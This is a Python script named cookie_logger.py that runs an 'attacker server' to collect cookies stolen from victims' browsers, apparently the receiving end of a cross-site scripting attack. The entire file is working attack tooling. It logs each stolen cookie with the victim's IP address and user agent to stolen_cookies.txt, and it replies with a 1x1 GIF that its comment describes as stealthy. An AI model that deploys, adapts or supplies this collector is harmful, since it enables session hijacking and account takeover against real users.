# cookie_logger.py
from http.server import HTTPServer, BaseHTTPRequestHandler
from datetime import datetime
import urllib.parse

class LoggingHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        # Parse the requested path and query parameters
        parsed_path = urllib.parse.urlparse(self.path)
        query_params = urllib.parse.parse_qs(parsed_path.query)

        # Extract the cookie value from the 'cookie' parameter
        stolen_cookie = query_params.get('cookie', ['No cookie found'])[0]

        # Prepare log data
        log_entry = f"""
        =======================================
        [!] Cookie Stolen!
        Timestamp: {datetime.now()}
        IP Address: {self.client_address[0]}
        User Agent: {self.headers['User-Agent']}
        Stolen Cookie: {stolen_cookie}
        =======================================\n
        """

        # Print to console and save to a file
        print(log_entry)
        with open("stolen_cookies.txt", "a") as log_file:
            log_file.write(log_entry)

        # Send a response back to the victim's browser (a 1x1 pixel GIF is common to be stealthy)
        self.send_response(200)
        self.send_header('Content-Type', 'image/gif')
        self.end_headers()
        self.wfile.write(b'GIF89a\x01\x00\x01\x00\x00\xff\x00\x00\x00\x00!\xf9\x04\x01\x00\x00\x00\x00,\x00\x00\x00\x00\x01\x00\x01\x00\x00\x02\x02D\x01\x00;')

if __name__ == '__main__':
    server_address = ('0.0.0.0', 8000) # Listens on all network interfaces, port 8000
    httpd = HTTPServer(server_address, LoggingHandler)
    print(f"Attacker server running on http://0.0.0.0:8000")
    print("Waiting for cookies...")
    httpd.serve_forever()
                                                 
